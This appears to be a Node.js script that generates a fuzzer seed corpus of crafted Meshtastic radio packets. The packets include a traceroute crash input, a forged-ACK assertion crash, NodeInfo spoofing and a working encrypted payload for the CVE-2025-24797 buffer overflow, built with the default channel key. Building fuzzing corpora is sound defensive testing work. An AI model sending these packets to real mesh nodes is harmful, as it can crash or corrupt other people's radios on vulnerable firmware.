// Attack-corpus generator for the meshtastic router fuzzer.
// Each entry = a serialized meshtastic.MeshPacket (what the fuzzer feeds the
// Router). Usage: node gen_attack_corpus.mjs [outdir]   (default /tmp/corpus)
import { writeFileSync, mkdirSync } from "node:fs";
import { createCipheriv } from "node:crypto";
import { join } from "node:path";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";
import { dirname, join as pjoin, resolve } from "node:path";
import { readFileSync } from "node:fs";

const here = dirname(fileURLToPath(import.meta.url));
const web = resolve(here, "../web");
const require = createRequire(pjoin(web, "package.json"));
const protobuf = require("protobufjs/light.js");
const descriptor = JSON.parse(readFileSync(pjoin(web, "src/generated/meshtastic.json"), "utf8"));

const root = protobuf.Root.fromJSON(descriptor);
const MeshPacket = root.lookupType("meshtastic.MeshPacket");
const Routing = root.lookupType("meshtastic.Routing");
const User = root.lookupType("meshtastic.User");
const Telemetry = root.lookupType("meshtastic.Telemetry");

const out = process.argv[2] || "/tmp/corpus";
mkdirSync(out, { recursive: true });

const BROADCAST = 0xffffffff;
const VICTIM = 0xdeadbeef; // "a real node" stand-in
const UNKNOWN = 0x80000001; // unknown source id

const cases = {
  // 1) trkill — the C6 traceroute crash: empty RouteDiscovery, want_response,
  //    from an unknown source. (Data encodes to 08 46 18 01.)
  "attack-trkill": {
    to: VICTIM, from: UNKNOWN, id: 1,
    decoded: { portnum: 70, want_response: true, payload: new Uint8Array(0) },
  },
  // 2) GHSA-4q84-546j-3mf5 — Routing error + want_response, broadcast.
  "attack-routing-wantresp": {
    to: BROADCAST, from: UNKNOWN, id: 2,
    decoded: {
      portnum: 5, // ROUTING_APP
      want_response: true,
      payload: Routing.encode(Routing.create({ error_reason: 8 /* NO_RESPONSE */ })).finish(),
    },
  },
  // 3) Node Blast shape — NodeInfo with a foreign MAC (poisoning primitive;
  //    must NOT crash, control case for the User path).
  "attack-nodeblast": {
    to: BROADCAST, from: UNKNOWN, id: 3,
    decoded: {
      portnum: 4, // NODEINFO_APP
      payload: User.encode(User.create({
        id: "!80000001", long_name: "Never gonna give you up", short_name: "RICK",
        macaddr: new Uint8Array([0x02, 0x42, 0x01, 0x00, 0x00, 0x01]), hw_model: 43,
      })).finish(),
    },
  },
  // 4) control — plain text, must never crash.
  "control-text": {
    to: BROADCAST, from: UNKNOWN, id: 4,
    decoded: { portnum: 1, payload: new TextEncoder().encode("hello mesh") },
  },
  // 4b) forged ACK — a text DM with a request_id the victim is NOT
  //     retransmitting. On fw <= 2.5.x stopRetransmission() does
  //     pending.erase(key) and asserts numErased == 1 -> crash. Fixed in the
  //     2.6 next-hop rework.
  "attack-forged-ack": {
    to: 0x12345678, from: UNKNOWN, id: 0x60001,  // to = the fuzzer node (isToUs)
    decoded: { portnum: 1, request_id: 0xdeadbeef, payload: new TextEncoder().encode("x") },
  },
  // 5) control — our own id as from (self NodeInfo; the forced-renumber path).
  "control-self-nodeinfo": {
    to: BROADCAST, from: 0x12345678, id: 5,
    decoded: {
      portnum: 4,
      payload: User.encode(User.create({
        id: "!12345678", long_name: "selfish", short_name: "SELF",
        macaddr: new Uint8Array([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff]), hw_model: 43,
      })).finish(),
    },
  },
};

for (const [name, obj] of Object.entries(cases)) {
  const bytes = MeshPacket.encode(MeshPacket.create(obj)).finish();
  writeFileSync(join(out, name + ".bin"), bytes);
  console.log(name, bytes.length, "B");
}

// 6) CVE-2025-24797 — the union overflow. ENCRYPTED variant: decrypts fine with
// the default LongFast key, then pb_decode writes Data.portnum into the union
// (overlapping encrypted.size) and FAILS on the stray 0xFF. which_payload_variant
// stays encrypted_tag -> rebroadcast memcpy(radioBuffer.payload, bytes, 10320)
// into a 240-byte buffer. Vulnerable: fw < 2.6.2 (fixed by dc100e4d3).
// Plaintext = Data{portnum=10320} (08 90 51) + 0xFF; one AES block, so CTR
// counter-width differences don't matter. Nonce = id(u64 LE)‖from(u32 LE).
{
  const from = UNKNOWN, id = 0x1000;
  const key = Buffer.from("d4f1bb3a20290759f0bcffabcf4e6901", "hex"); // defaultpsk (idx 1)
  const nonce = Buffer.alloc(16);
  nonce.writeBigUInt64LE(BigInt(id), 0);
  nonce.writeUInt32LE(from >>> 0, 8);
  const plain = Buffer.from([0x08, 0x90, 0x51, 0xff]); // portnum=10320, stray byte
  const ct = createCipheriv("aes-128-ctr", key, nonce).update(plain);
  const bytes = MeshPacket.encode(MeshPacket.create({
    to: BROADCAST, from, id, channel: 8, hop_limit: 3, hop_start: 3, encrypted: ct,
  })).finish();
  writeFileSync(join(out, "attack-union-overflow.bin"), bytes);
  console.log("attack-union-overflow", bytes.length, "B");
}

// --- sequences: NodeInfo first, attack second --------------------------------
// The fuzzer runs the whole corpus in ONE process (argv order = the shell's
// alphabetical glob) and NodeDB persists between inputs, so seqNNa-* before
// seqNNb-* IS a multi-packet sequence. Single-packet sweeps only ever see
// UNKNOWN senders; these register the sender first and then hit the branches
// that only exist for KNOWN nodes: named-sender %f logging, reply routing via
// the nodedb, updateUser hasChanged forwarding, ack generation.

const HARNESS = 0x12345678;  // the fuzzer node's own id (router_fuzzer.cpp)
const KEY = Buffer.from("d4f1bb3a20290759f0bcffabcf4e6901", "hex");

function unionCraftPlain() { return Buffer.from([0x08, 0x90, 0x51, 0xff]); }
function encrypt(id, from, plain) {
  const nonce = Buffer.alloc(16);
  nonce.writeBigUInt64LE(BigInt(id >>> 0), 0);
  nonce.writeUInt32LE(from >>> 0, 8);
  return createCipheriv("aes-128-ctr", KEY, nonce).update(plain);
}
function nodeinfoPkt(num, id, longName, shortName) {
  return {
    to: BROADCAST, from: num, id,
    decoded: { portnum: 4, payload: User.encode(User.create({
      id: "!" + num.toString(16), long_name: longName, short_name: shortName,
      macaddr: new Uint8Array([0x02, 0x42, 0x51, 0xe0, 0, 1]), hw_model: 43,
      public_key: new Uint8Array(32).fill(7),  // present (NodeDB stores it); PKI crypto not needed
    })).finish() },
  };
}

const K = (n) => 0x51e00000 + n;  // one known-sender id per sequence
const seqs = {
  // 1) known-source TRACEROUTE reply: the wedge path with the source in the
  //    nodedb (reply routing via next_hop + printRoute with a named node).
  "seq01a-nodeinfo-K1": nodeinfoPkt(K(1), 0x5101, "Known One", "KN1"),
  "seq01b-traceroute-known": {
    to: HARNESS, from: K(1), id: 0x5102,
    decoded: { portnum: 70, want_response: true, payload: new Uint8Array(0) },
  },
  // 2) known-sender TELEMETRY: %f logging via getSenderShortName's known branch.
  "seq02a-nodeinfo-K2": nodeinfoPkt(K(2), 0x5201, "Known Two", "KN2"),
  "seq02b-telemetry-known": {
    to: BROADCAST, from: K(2), id: 0x5202,
    decoded: { portnum: 67, payload: Telemetry.encode(Telemetry.create({
      time: 1, environment_metrics: { temperature: 3.4e38, relative_humidity: 3.4e38 },
    })).finish() },
  },
  // 3) known-source ROUTING want_response (allocReply/sendResponse for a named node).
  "seq03a-nodeinfo-K3": nodeinfoPkt(K(3), 0x5301, "Known Three", "KN3"),
  "seq03b-routing-wantresp-known": {
    to: HARNESS, from: K(3), id: 0x5302,
    decoded: { portnum: 5, want_response: true,
      payload: Routing.encode(Routing.create({ error_reason: 8 })).finish() },
  },
  // 4) changed-name NodeInfo: updateUser hasChanged -> NodeInfoModule's
  //    allocCopy -> sendToPhone forward (the pool-exhaustion NULL-deref site).
  "seq04a-nodeinfo-K4": nodeinfoPkt(K(4), 0x5401, "First Name", "ONE"),
  "seq04b-nodeinfo-K4-renamed": nodeinfoPkt(K(4), 0x5402, "Second Name", "TWO"),
  // 5) union-overflow plaintext from a KNOWN sender (different rebroadcast and
  //    decode-failure branches than the unknown-source original).
  "seq05a-nodeinfo-K5": nodeinfoPkt(K(5), 0x5501, "Known Five", "KN5"),
  "seq05b-union-known": {
    to: BROADCAST, from: K(5), id: 0x5502, channel: 8, hop_limit: 3, hop_start: 3,
    encrypted: encrypt(0x5502, K(5), unionCraftPlain()),
  },
  // 6) DM text with want_ack from a known sender: ack generation
  //    (allocAckNak -> allocForSending) with the sender resolved.
  "seq06a-nodeinfo-K6": nodeinfoPkt(K(6), 0x5601, "Known Six", "KN6"),
  "seq06b-dm-wantack-known": {
    to: HARNESS, from: K(6), id: 0x5602, want_ack: true,
    decoded: { portnum: 1, payload: new TextEncoder().encode("ack me") },
  },
};

for (const [name, obj] of Object.entries(seqs)) {
  const bytes = MeshPacket.encode(MeshPacket.create(obj)).finish();
  writeFileSync(join(out, name + ".bin"), bytes);
  console.log(name, bytes.length, "B");
}
